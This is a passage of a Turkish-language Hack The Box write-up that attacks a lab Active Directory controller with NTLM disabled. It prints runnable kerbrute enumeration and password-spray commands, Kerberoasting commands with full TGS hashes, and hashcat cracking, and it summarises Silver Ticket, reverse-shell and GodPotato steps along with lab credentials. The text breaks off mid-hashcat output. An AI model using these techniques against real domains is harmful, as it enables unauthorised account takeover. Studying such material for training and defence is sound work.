---
title: "Hack The Box — Scrambled Writeup"
date: "2026-12-08"
tags: ["Active Directory", "NTLM Disabled", "Kerberos-only Enum", "Kerbrute", "Password Policy Abuse", "Kerberoasting", "Silver Ticket", "MSSQL", "GodPotato", "SeImpersonatePrivilege", "CRTP"]
excerpt: "NTLM'in tamamen devre dışı bırakıldığı bir Active Directory ortamında, web sitesinde sızdırılan bir parola sıfırlama politikası ve Kerberos-only kullanıcı numaralandırması ile ilk kimlik bilgisinin elde edilmesi; ardından Kerberoasting ile bir SQL servis hesabının ele geçirilmesi, bu hesabın NT hash'iyle sahte bir Silver Ticket üretilerek MSSQL üzerinde Administrator'a yükseltilmesi, veritabanında bulunan ikinci bir kimlik bilgisi ile xp_cmdshell üzerinden komut çalıştırılması ve son olarak SeImpersonatePrivilege ayrıcalığının GodPotato ile istismar edilerek NT AUTHORITY\\SYSTEM yetkisi kazanılması."
read: "18 dk"
---

## 1. Executive Summary

Bu değerlendirmede `scrm.local` Active Directory ortamındaki `DC1` (Domain Controller) sunucusuna karşı, kimlik doğrulaması gerektirmeyen bir **web sitesi** ve **Kerberos protokolü** üzerinden başlanmış ve Domain Controller üzerinde **NT AUTHORITY\SYSTEM** yetkisi elde edilerek test tamamlanmıştır.

Ortamın en belirleyici özelliği, önceki bir güvenlik ihlali sonrası **NTLM kimlik doğrulamasının ağ genelinde tamamen devre dışı bırakılmış** olmasıydı (`NTLM:False`). Bu, NTLM'e dayanan klasik enumeration araçlarını (`nxc smb`, `ldapsearch` anonim bind) işlevsiz bıraktı ve doğrudan **Kerberos protokolünü** kullanan bir yaklaşım gerektirdi. Web sitesinde yayınlanan bir parola sıfırlama duyurusu, destek hattına ulaşılamadığında kullanıcı parolasının **kullanıcı adıyla aynı** yapılacağını açıkça belirtmekteydi. `kerbrute` ile Kerberos pre-authentication üzerinden geçerli kullanıcı adları tespit edilmiş, bu politika suistimal edilerek **`ksimpson:ksimpson`** kimlik bilgisiyle ilk domain erişimi sağlanmıştır.

Elde edilen Kerberos bileti ile yapılan **Kerberoasting** saldırısında, MSSQL servisine bağlı **`sqlsvc`** hesabının TGS bileti ele geçirilmiş ve `hashcat` ile kırılarak **`Pegasus60`** parolası elde edilmiştir. Bu parolanın NT hash'i hesaplanarak, yalnızca MSSQL servisini (`MSSQLSvc/dc1.scrm.local:1433`) hedef alan sahte bir **Silver Ticket** üretilmiş; bu bilet ile MSSQL'e **`Administrator`** kimliğiyle bağlanılmıştır. Veritabanında bulunan bir İK (HR) uygulamasına ait tabloda, Active Directory senkronizasyonu için kullanılan **`MiscSvc`** hesabının kimlik bilgisi bulunmuştur. `xp_cmdshell` ile elde edilen komut çalıştırma yeteneği, `sqlsvc` servis hesabının sahip olduğu **`SeImpersonatePrivilege`** ayrıcalığı ile birleştirilmiş; **GodPotato** aracı kullanılarak doğrudan **NT AUTHORITY\SYSTEM** yetkisine ulaşılmış ve hem User hem Root flag'leri bu yetkiyle okunmuştur.

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **zayıf bir parola sıfırlama politikası, Kerberoasting'e açık bir servis hesabı, Silver Ticket ile servis seviyesinde yetki sahteciliği ve klasik bir SeImpersonatePrivilege (Potato ailesi) zafiyeti** üzerinden Domain Controller'ın tamamı ele geçirilmiştir.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC1.scrm.local` |
| IP | `10.129.144.119` |
| Domain | `scrm.local` (NetBIOS: `SCRM`) |
| Kritik Servisler | HTTP (80, IIS), Kerberos (88), LDAP/AD CS (389/636/3268/3269), MSSQL (1433), WinRM (5985), bilinmeyen özel servis (4411) |
| Başlangıç Erişimi | Yok (unauthenticated → web sitesi + Kerberos enumeration) |
| Özel Not | **NTLM ağ genelinde devre dışı** — tüm enumeration ve kimlik doğrulama Kerberos üzerinden yürütülmüştür. |

---

## 3. Cyber Kill Chain Özeti

| # | Aşama | Ne Yapıldı | Detay |
|---|---|---|---|
| 1 | **Keşif (Reconnaissance)** | Nmap ile port taraması yapıldı; AD servisleri yanında MSSQL (1433) ve kimliği belirsiz özel bir servis (4411) bulundu. Web sitesinde (80) bir parola sıfırlama politikası açığa çıktı: parola unutulursa, kullanıcı adıyla aynı yapılıyor. | §5.1 – §5.2 |
| 2 | **Kerberos Üzerinden Kullanıcı Numaralandırması** | NTLM devre dışı olduğundan klasik SMB/LDAP null-bind yöntemleri başarısız oldu. `kerbrute userenum`, Kerberos pre-authentication farkını kullanarak 5 geçerli kullanıcı adı buldu. | §5.3 |
| 3 | **Parola Politikası Suistimali ile Kimlik Bilgisi Erişimi** | Bulunan kullanıcı adlarının büyük/küçük harf varyasyonlarıyla `kerbrute passwordspray` çalıştırıldı; `ksimpson:ksimpson` kombinasyonu geçerli çıktı ve ilk domain kimlik bilgisi elde edildi. | §5.4 |
| 4 | **Kerberoasting ile Servis Hesabı Ele Geçirme** | `ksimpson` bileti ile LDAP tam kullanıcı listesi çıkarıldı; `sqlsvc` hesabının SPN'i (`MSSQLSvc/dc1.scrm.local:1433`) Kerberoast edilip `hashcat` ile kırılarak **`Pegasus60`** parolası elde edildi. | §5.5 – §5.7 |
| 5 | **Silver Ticket ile MSSQL Üzerinde Yetki Yükseltme** | `sqlsvc`'nin NT hash'i kullanılarak yalnızca MSSQL SPN'ini hedef alan bir Silver Ticket sahtecilik edildi; bu ticket ile `Administrator` kimliğinde MSSQL'e bağlanılıp `ScrambleHR` veritabanında `MiscSvc` kimlik bilgisi bulundu. | §5.8 – §5.10 |
| 6 | **xp_cmdshell + SeImpersonatePrivilege (GodPotato) ile SYSTEM** | `xp_cmdshell` etkinleştirilip bir PowerShell reverse shell tetiklendi; elde edilen `sqlsvc` kabuğunun `SeImpersonatePrivilege` ayrıcalığı GodPotato ile istismar edilerek SYSTEM elde edildi ve her iki flag okundu. | §5.11 – §5.13 |

---

## 4. Attack Narrative (Saldırı Zinciri Diyagramı)

```text
[nmap] → AD servisleri (88/389/445...) + MSSQL (1433) + bilinmeyen özel servis (4411) + NTLM: False
      │
      ▼
[http://.../passwords.html] → "Parola unutulursa, kullanıcı adıyla aynı yapılır"
      │
      ▼
[kerbrute userenum] → ASMITH, JHALL, KSIMPSON, KHICKS, SJENKINS (geçerli kullanıcılar)
      │
      ▼
[kerbrute passwordspray — case varyasyonları] → ksimpson:ksimpson (geçerli giriş)
      │
      ▼
[impacket-getTGT] → ksimpson.ccache
      │ nxc ldap --use-kcache --users → tam domain kullanıcı listesi (15 kullanıcı)
      ▼
[impacket-GetUserSPNs — Kerberoasting] → sqlsvc (MSSQLSvc/dc1.scrm.local:1433) TGS bileti
      │
      ▼
[hashcat -m 13100, rockyou.txt] → sqlsvc:Pegasus60
      │
      ▼
[NT hash hesapla (MD4/UTF-16LE)] → impacket-ticketer (Silver Ticket, SPN: MSSQLSvc)
      │ impersonate: Administrator (RID 500)
      ▼
[impacket-mssqlclient -k] → SCRM\administrator olarak MSSQL'e bağlanıldı
      │ ScrambleHR.dbo.UserImport → MiscSvc:ScrambledEggs9900 (yan ürün, kullanılmadı)
      ▼
[xp_cmdshell etkinleştirildi] → whoami: scrm\sqlsvc
      │ PowerShell reverse shell tetiklendi
      ▼
[Reverse Shell] → scrm\sqlsvc
      │ whoami /priv → SeImpersonatePrivilege: Enabled
      ▼
[GodPotato-NET4.exe] → DCOM/OXID Resolver token hırsızlığı → NT AUTHORITY\SYSTEM
      │
      ▼
[GodPotato ile dosya okuma] → USER FLAG (miscsvc) + ROOT FLAG (Administrator)
```

---

## 5. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 5.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.144.119 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Scramble Corp Intranet
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-08 12:40:56Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC1.scrm.local
| Not valid before: 2024-09-04T11:14:45
|_Not valid after:  2121-06-08T22:39:53
|_ssl-date: 2026-12-08T12:44:06+00:00; 0s from scanner time.
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC1.scrm.local
| Not valid before: 2024-09-04T11:14:45
|_Not valid after:  2121-06-08T22:39:53
|_ssl-date: 2026-12-08T12:44:05+00:00; -1s from scanner time.
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-08T12:39:40
|_Not valid after:  2056-12-08T12:39:40
|_ssl-date: 2026-12-08T12:44:06+00:00; 0s from scanner time.
| ms-sql-info:
|   10.129.144.119:1433:
|     Version:
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC1.scrm.local
| Not valid before: 2024-09-04T11:14:45
|_Not valid after:  2121-06-08T22:39:53
|_ssl-date: 2026-12-08T12:44:06+00:00; 0s from scanner time.
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-08T12:44:05+00:00; -1s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC1.scrm.local
| Not valid before: 2024-09-04T11:14:45
|_Not valid after:  2121-06-08T22:39:53
4411/tcp  open  found?
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, GenericLines, JavaRMI, Kerberos, LANDesk-RC, LDAPBindReq, LDAPSearchReq, NCP, NULL, NotesRPC, RPCCheck, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServer, TerminalServerCookie, WMSRequest, X11Probe, afp, giop, ms-sql-s, oracle-tns:
|     SCRAMBLECORP_ORDERS_V1.0.3;
|   FourOhFourRequest, GetRequest, HTTPOptions, Help, LPDString, RTSPRequest, SIPOptions:
|     SCRAMBLECORP_ORDERS_V1.0.3;
|_    ERROR_UNKNOWN_COMMAND;
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49666/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49676/tcp open  msrpc         Microsoft Windows RPC
49703/tcp open  msrpc         Microsoft Windows RPC
49710/tcp open  msrpc         Microsoft Windows RPC
```

**Gözlem 1 — NTLM Devre Dışı:**

```bash
nxc smb 10.129.144.119 --generate-hosts-file hosts
```
```text
SMB         10.129.144.119  445    DC1              [*]  x64 (name:DC1) (domain:scrm.local) (signing:True) (SMBv1:None) (NTLM:False)
```

`(NTLM:False)` ifadesi bu ortamda **NTLM kimlik doğrulamasının ağ genelinde kapatıldığını** gösteriyor — bu, standart SMB/LDAP null-session enumeration'ı işe yaramaz hale getiriyor ve tüm sonraki adımların **Kerberos üzerinden** yürütülmesini zorunlu kılıyor.

**Gözlem 2 — Bilinmeyen Özel Servis (4411):** Nmap'in hiçbir imzayla eşleştiremediği bu port, `SCRAMBLECORP_ORDERS_V1.0.3` adında özel bir uygulama protokolü döndürüyor. Bu servis, muhtemelen `MiscSvc` hesabının çalıştırdığı özel bir .NET uygulamasına ait (bkz. §5.14 — Alternatif Yol notu); bu testte ayrıca derinlemesine incelenmedi çünkü asıl zincir daha hızlı sonuç verdi.

```bash
echo "10.129.144.119 DC1 DC1.scrm.local scrm.local" >> /etc/hosts
```

---

### 5.2 Bulgu #1 — Web Sitesinde Sızdırılmış Parola Sıfırlama Politikası (CWE-521)

```text
http://10.129.144.119/passwords.html
```

```text
Password Resets

Our self service password reset system will be up and running soon but in the meantime please
call the IT support line and we will reset your password. If no one is available please leave a
message stating your username and we will reset your password to be the same as the username.
```

**Neden bu kritik:** Sayfa, destek hattına ulaşılamadığında kullanıcı parolasının **doğrudan kullanıcı adıyla aynı** yapılacağını açıkça belirtiyor. Bu, saldırganın elindeki geçerli kullanıcı adı listesini doğrudan **olası parola listesine** çevirmesine izin veren son derece zayıf bir süreç.

NTLM kapalı olduğu için klasik yollar denendi ve hepsi engellendi:

```bash
nxc smb 10.129.144.119 -u 'guest' -p ''
```
```text
SMB         10.129.144.119  445    DC1              [*]  x64 (name:DC1) (domain:scrm.local) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.144.119  445    DC1              [-] scrm.local\guest: STATUS_NOT_SUPPORTED
```

```bash
nxc smb 10.129.144.119 -u '' -p ''
```
```text
SMB         10.129.144.119  445    DC1              [-] scrm.local\: STATUS_NOT_SUPPORTED
```

```bash
nxc ldap 10.129.144.119 -u '' -p '' --users
```
```text
LDAP        10.129.144.119  389    DC1              [-] scrm.local\: STATUS_NOT_SUPPORTED
LDAP        10.129.144.119  389    DC1              [-] Error in searchRequest -> operationsError: 000004DC: LdapErr: DSID-0C090A5C, comment: In order to perform this operation a successful bind must be completed on the connection., data 0, v4563
```

```bash
ldapsearch -x -H ldap://10.129.144.119 -b "DC=scrm,DC=local" "(objectClass=user)" sAMAccountName
```
```text
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090A5C, comment: In order to perform this operation a successful bind must be completed on the connection., data 0, v4563
```

**Analiz:** `nxc smb`, `nxc ldap` ve `ldapsearch` arka planda NTLM Simple Bind kullanmaya çalıştığı için hepsi `STATUS_NOT_SUPPORTED` / `operationsError` ile reddedildi. Bu, araç seçimini doğrudan **Kerberos-native** bir yönteme kaydırdı.

---

### 5.3 Bulgu #2 — Kerberos Pre-Authentication ile Kullanıcı Numaralandırması (Kerbrute)

`kerbrute`, bir kullanıcı adını AS-REQ içinde gönderip KDC'nin döndürdüğü hata koduna bakar: kullanıcı yoksa `KDC_ERR_C_PRINCIPAL_UNKNOWN`, varsa (parola yanlış olsa dahi) `KDC_ERR_PREAUTH_REQUIRED` döner. Bu mekanizma NTLM'e hiç ihtiyaç duymaz.

```bash
kerbrute userenum -d scrm.local --dc 10.129.144.119 /usr/share/wordlists/kerberos_enum_userlists/A-ZSurnames.txt
```
```text
2026/12/08 08:03:49 >  [+] VALID USERNAME:	 ASMITH@scrm.local
2026/12/08 08:04:58 >  [+] VALID USERNAME:	 JHALL@scrm.local
2026/12/08 08:05:05 >  [+] VALID USERNAME:	 KSIMPSON@scrm.local
2026/12/08 08:05:09 >  [+] VALID USERNAME:	 KHICKS@scrm.local
2026/12/08 08:05:57 >  [+] VALID USERNAME:	 SJENKINS@scrm.local
2026/12/08 08:06:46 >  Done! Tested 13000 usernames (5 valid) in 177.261 seconds
```

**Etki:** 5 geçerli kullanıcı adı doğrulandı: `ASMITH`, `JHALL`, `KSIMPSON`, `KHICKS`, `SJENKINS`.

---

### 5.4 Bulgu #3 — Parola Politikası Suistimali ile İlk Kimlik Bilgisi (Kerbrute Passwordspray)

§5.2'de bulunan politika gereği, her kullanıcının parolasının kendi kullanıcı adıyla aynı olabileceği varsayımıyla, bulunan 5 kullanıcı adının **büyük/küçük harf varyasyonları** hem kullanıcı adı hem parola listesi olarak hazırlandı:

```bash
echo -e "asmith\nAsmith\nASMITH\njhall\nJhall\nJHALL\nksimpson\nKsimpson\nKSIMPSON\nkhicks\nKhicks\nKHICKS\nsjenkins\nSjenkins\nSJENKINS" > users.txt
cp users.txt passwords.txt
```

```bash
while read pass; do
    kerbrute passwordspray -d scrm.local --dc 10.129.144.119 users.txt "$pass" | grep -i "success\|valid"
done < passwords.txt
```
```text
2026/12/08 08:13:36 >  Done! Tested 15 logins (0 successes) in 0.524 seconds
2026/12/08 08:13:37 >  Done! Tested 15 logins (0 successes) in 0.682 seconds
2026/12/08 08:13:38 >  Done! Tested 15 logins (0 successes) in 0.688 seconds
2026/12/08 08:13:38 >  Done! Tested 15 logins (0 successes) in 0.692 seconds
2026/12/08 08:13:39 >  Done! Tested 15 logins (0 successes) in 0.517 seconds
2026/12/08 08:13:39 >  Done! Tested 15 logins (0 successes) in 0.522 seconds
2026/12/08 08:13:40 >  [+] VALID LOGIN:	 KSIMPSON@scrm.local:ksimpson
2026/12/08 08:13:40 >  [+] VALID LOGIN:	 Ksimpson@scrm.local:ksimpson
2026/12/08 08:13:40 >  [+] VALID LOGIN:	 ksimpson@scrm.local:ksimpson
2026/12/08 08:13:40 >  Done! Tested 15 logins (3 successes) in 0.678 seconds
2026/12/08 08:13:46 >  Done! Tested 15 logins (0 successes) in 5.634 seconds
2026/12/08 08:13:51 >  Done! Tested 15 logins (0 successes) in 5.810 seconds
2026/12/08 08:13:52 >  Done! Tested 15 logins (0 successes) in 0.678 seconds
2026/12/08 08:13:53 >  Done! Tested 15 logins (0 successes) in 0.542 seconds
2026/12/08 08:13:53 >  Done! Tested 15 logins (0 successes) in 0.707 seconds
2026/12/08 08:13:54 >  Done! Tested 15 logins (0 successes) in 0.706 seconds
2026/12/08 08:13:55 >  Done! Tested 15 logins (0 successes) in 0.695 seconds
2026/12/08 08:13:56 >  Done! Tested 15 logins (0 successes) in 0.682 seconds
```

**Etki:** `ksimpson` kullanıcısının parolasının (harf büyüklüğünden bağımsız olarak Kerberos AS-REQ'in kullanıcı adını case-insensitive değerlendirmesi nedeniyle üç varyasyonda da) **kendi kullanıcı adıyla aynı** (`ksimpson`) olduğu doğrulandı. Bu, domaine giriş yapabilen ilk kimlik bilgisi.

---

### 5.5 Bulgu #4 — TGT Alımı ve Tam Domain Kullanıcı Listesi

```bash
impacket-getTGT scrm.local/ksimpson:ksimpson -dc-ip 10.129.144.119
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in ksimpson.ccache
```

```bash
export KRB5CCNAME=ksimpson.ccache
```

**Neden `export KRB5CCNAME` gerekli:** Impacket ve NetExec gibi araçlar, Kerberos bileti kullanırken (`-k`) bileti dosyadan değil, bu ortam değişkeninde belirtilen ccache dosyasından okur; bu adım olmadan "Kerberos ile kimlik doğrula" bayrağı (`-k --use-kcache`) hiçbir ticket bulamaz.

```bash
nxc ldap 10.129.144.119 -u 'ksimpson' -k --use-kcache --users
```
```text
LDAP        10.129.144.119  389    DC1              [*] None (name:DC1) (domain:SCRM.LOCAL) (signing:None) (channel binding:Never) (NTLM:False)
LDAP        10.129.144.119  389    DC1              [+] SCRM.LOCAL\ksimpson from ccache
LDAP        10.129.144.119  389    DC1              [*] Enumerated 15 domain users: SCRM.LOCAL
LDAP        10.129.144.119  389    DC1              -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        10.129.144.119  389    DC1              administrator                 2021-11-07 19:35:59 0        Built-in account for administering the computer/domain
LDAP        10.129.144.119  389    DC1              Guest                         <never>             0        Built-in account for guest access to the computer/domain
LDAP        10.129.144.119  389    DC1              krbtgt                        2020-01-26 14:15:47 0        Key Distribution Center Service Account
LDAP        10.129.144.119  389    DC1              tstar                         2021-11-05 10:55:51 0
LDAP        10.129.144.119  389    DC1              asmith                        2020-02-08 17:29:01 52
LDAP        10.129.144.119  389    DC1              sjenkins                      2020-02-08 18:11:26 53
LDAP        10.129.144.119  389    DC1              sdonington                    2020-02-08 18:11:54 0
LDAP        10.129.144.119  389    DC1              backupsvc                     2021-10-31 16:49:04 0        Backup system service
LDAP        10.129.144.119  389    DC1              jhall                         2021-10-31 17:09:23 51
LDAP        10.129.144.119  389    DC1              rsmith                        2021-10-31 17:09:54 0
LDAP        10.129.144.119  389    DC1              ehooker                       2021-11-03 15:02:41 0
LDAP        10.129.144.119  389    DC1              khicks                        2021-11-01 11:36:08 66
LDAP        10.129.144.119  389    DC1              sqlsvc                        2021-11-03 12:32:02 0        SQL server
LDAP        10.129.144.119  389    DC1              miscsvc                       2021-11-03 14:07:47 0        Miscellaneous scheduled tasks and services
LDAP        10.129.144.119  389    DC1              ksimpson                      2021-11-03 20:30:57 0
```

**Analiz:** Geçerli bir Kerberos bileti elde edince, NTLM kapalı olsa dahi `nxc`'nin `--use-kcache` modu LDAP üzerinde sorunsuz çalışıyor. Listede dikkat çeken iki hesap var: **`sqlsvc`** (açıklaması "SQL server" — MSSQL'in servis hesabı) ve **`miscsvc`** (açıklaması "Miscellaneous scheduled tasks and services" — muhtemelen §5.1'de bulunan gizemli 4411 portundaki özel uygulamayı çalıştıran hesap).

---

### 5.6 Bulgu #5 — Kerberoasting: sqlsvc Hesabının TGS Biletinin Ele Geçirilmesi (CWE-521 / Kerberoast)

```bash
impacket-GetUserSPNs scrm.local/ksimpson -k -no-pass -dc-host DC1.scrm.local -request -outputfile kerberoast.txt
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName          Name    MemberOf  PasswordLastSet             LastLogon                   Delegation
----------------------------  ------  --------  --------------------------  --------------------------  ----------
MSSQLSvc/dc1.scrm.local:1433  sqlsvc            2021-11-03 12:32:02.351452  2026-12-08 07:39:38.260792
MSSQLSvc/dc1.scrm.local       sqlsvc            2021-11-03 12:32:02.351452  2026-12-08 07:39:38.260792
```

**Neden bu çalışıyor:** `sqlsvc` hesabının bir SPN'si (`MSSQLSvc/...`) olduğu için, herhangi bir kimlik doğrulanmış domain kullanıcısı bu hesap adına bir **TGS bileti** talep edebilir. Bu bilet, `sqlsvc`'nin parolasından türetilen bir anahtarla şifrelenmiştir — yani bilet **offline olarak kırılabilir**.

```bash
nxc ldap DC1.scrm.local -u 'ksimpson' -k --use-kcache --kerberoasting kerberoast.txt
```
```text
LDAP        DC1.scrm.local  389    DC1              [*] None (name:DC1) (domain:SCRM.LOCAL) (signing:None) (channel binding:Never) (NTLM:False)
LDAP        DC1.scrm.local  389    DC1              [+] SCRM.LOCAL\ksimpson from ccache
LDAP        DC1.scrm.local  389    DC1              [*] Skipping disabled account: krbtgt
LDAP        DC1.scrm.local  389    DC1              [*] Total of records returned 1
LDAP        DC1.scrm.local  389    DC1              [*] sAMAccountName: sqlsvc, memberOf: [], pwdLastSet: 2021-11-03 12:32:02.351452, lastLogon: 2026-12-08 07:39:38.260792
LDAP        DC1.scrm.local  389    DC1              $krb5tgs$23$*sqlsvc$SCRM.LOCAL$scrm.local\sqlsvc*$41d7d7b7362e0a2467d4bf71535127a2$bfa654c509f33cf73b68fc2efb355b9ea41180c09c3ca782e782a8b341b1dff04b0cced0e778ce68c595dc9929a7fd240e59cb5132916f27c7d75dacec1408accb80a42bdd1ef17bedea23ad308ac00e1444dc4aaa52e810483b23b05613e12d6e4746f86d96b00b628e2f6e291957c53336593cf50606ef3d19a5998ce6cb88e26d34cbb29326099ad4543f2f4ae0463286404a145479eee4274cba7bb8fdde31f872754f7b7d7e5743f065b89fe35d785abd46ec12018f690b7f7f96e6a32a46c0dafda705cee2146852ff48b7d7dc92f1061123b2e3e681cb60ec9a9442b0c974e5531689a0cb74a3a4cc9c5abbb6586caf4039127c6974960dc4d7069d7467536e11f7fc67def2aa18c480543b1e779249443aba70b998440bdf29fd680fd0dbceef1f8784c55d9252350db638067e84b6bf5df4e756e597ca27b54083210922d20ecfcfd54e228a6e1c9af6a11df49e3c0a219f81c04582cf0111f58671fede38da52eaeadaf9e9c39861fdc347f877adb9fa46fe95fc4f3256f5285c54f89672db6595ee2e39e56fc04eb0cbd19638c07e11bc86bc6b93aa70503a224b68372b4fbea794bc7d14bfdf217bbd7ce68a85cbe3ee4ed1e1bb0a7be215e78566348a063855c519e1fde364d3abc2dcae9248ad63e9f407dd712de33d72b65177d04d959a981881f7eac0eecc79e035dcec2c76b4c02719a0642f1ff1954ef604a582ced9db207e99500d370758604fc16b9bf5b165780a959df58dc2c4d27aa3dd013e7e2fd2b904eb3e2b01ed354a4be5a5a70415c44b46119572814b75fe879555e0379138e7ef57829fe2f500fdd5d33687900fa63bb9bcae55ed982c73045caa82d20b4a6c8796624bfaca2e32ea4ad39698c2f7242ea828d621d94c69adb6d96ecbff62097506a2fd829fd5d4e4f3413be9f7eac792815ef223730c857eb353cf4878b2ce9f0758f7e0ccf2d12e9275089dabe0f4a6fc6a673a1b092977c943a4d49c1e0de43397240f5cd4399f3086f26000aa36237d38022568993d5eb21e72d388ecf7e5d375092af26b8a5ba47659996593684568be2edd14953680f2c4d3554d1a89f46ca625e6c8794560a32e7aab81dfa83750a6d2eb94bb30a453af80b3425c249a33791a9c104631dcd50c9f8c0af95013b833f93dfbfc218dc3213bf6e812b24a49ee56e1494239680a3f16f00780a9e80a40741fdd8efddfc80d141bc8b97f74f2a284992133c8fc784e0b5167d4d094af3634d321f7b4bab7c194cb84eede22339e2026791467bb711658c4ec91239f067b65d123d85e58867a15786e473abaa1e163b4fee7423c5246eae7462fd65ad3408af3839f0b96b563cb520fbb609edbae8626ca2ef5f377011b630b979f2d592d899d4456e23681f6285b4f14bf430134085ebe75b83972419be36235d6125965
```

**Etki:** `kerberoast.txt` dosyasına iki geçerli TGS bileti (`$krb5tgs$23$...`) kaydedildi.

---

### 5.7 Bulgu #6 — Offline Hash Kırımı (Hashcat 13100)

```bash
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
```
```text
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12400F, 1872/3745 MB (1872 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 2 digests; 2 unique digests, 2 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (1612 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*sqlsvc$SCRM.LOCAL$scrm.local/sqlsvc*$21f94ab17d9054401e6a613fa48cdf27$e8fee0ee86d1dc1dc587038e99e96a4d4accd2182738f9af73c0611f9a4529897c7517f0f719a875b923a013743c2ba35f2f30e634ec4d0f90f9855f4ad7829306ebad479c11eb9ab202954e404af823704c5e7d369de93943a94615a25a13ad04ae373301226a39dae57fca81e1490f5183e0e93d5dc9b03222b7b0053d91eee3f9eed60b435fe6b0521c894c3d51da8fa20d892aa0aa6b3dfda545b94811474269cf1700c496bab9f63750e5ce8d4c28e52c09092ce2aec496053a81d07f74b3e2951fc25130949809597dab8f6a66b2ce70982bc12dbd9604ab8bdc68e47784ff7cc616ed6de24f97f260623901910f1ee34b53ea1092f954a0466f15e5e47d778969866af4d2a38fbb0b67fd26f124d06ab1c967cd7083473178e1756b47619c9c086f95eef54af8a8411ed7a8487174c4b95450189670a53d084a4884cdcc5c453dbc6b709d129adbecbca707bba9f6074511edf3d9e0296c62aceff86ac519d1d5f101027bfeb3ab3c9d898dd06e7266c1b8db7a7529ebc2e94cd60c15ced1c239c78fecda3902372aca3b385ebd8a771478c2ecc1e1228de54ac57a61f32f3352f957cad2783c8462b73eca7afd21d489b1e8cb5dd20e2b61ea0b4c5766766f45d1393e81f07b414037539a82d85396eef378ca59f2906031a1b14e270e55491fc8d8612498f873123e1e3abf79283106bd4648d051aa0b8f5a0cbe61e7dbd102b9e73f10d4e432324e1dbfdef66ff7773f90681bb2fa661b531b0e7e358d2435b574dea6e9a57b740ca181a222401fb740a3c7b45abfd3982c41556e8dbe7c833a751fd2649fff2a7c23a6eaabf410b2a929ba1906c75d3da27516859f52a4b1b85d65502753385438a0ead7c0ecec61717adb7e35bbb757c294b53713873e29c20fa111abd06bfade9e04d4cdccee4c55a75467da96669c1f82e819f8bc748203e5fcf49ec457ab9ee6f63fd919f6334b9adaa20d1f2ac4d9bc77c5ac9285793ddc91aeeeca7eafa7cf5f57c906a7917c278e1ce07e8fc97ea03cefa78a21906fff71f22d658289491e91d77c252bec911ac719f52ecf91bc849bc016731cd0968f03f7ebb2f238d7e47ce5a492b03a1baa1ddedd8f292ce84400b4ec204b36dbca25e43788d309562b28ac982e32a9d23b23eac34171d99e616753eb6e6a9b22541cec0807bdf0d0a83cc7933f7e94e0d5c1e64a6c2c0fd3d2908c8b01ddc0d29f19a7dcd379b59874fc2834303afb7420d7c253aeb17e47e50eed71985bde5b9b6223f2c1aadaea192a71c1d71bad5fe9c0ccb9c6c679ada1377640108fbae73fbce0c6964fcc48d323004ece62515458ed56d4ec75d8db9d413c4c9eaa46c178572520a7f076df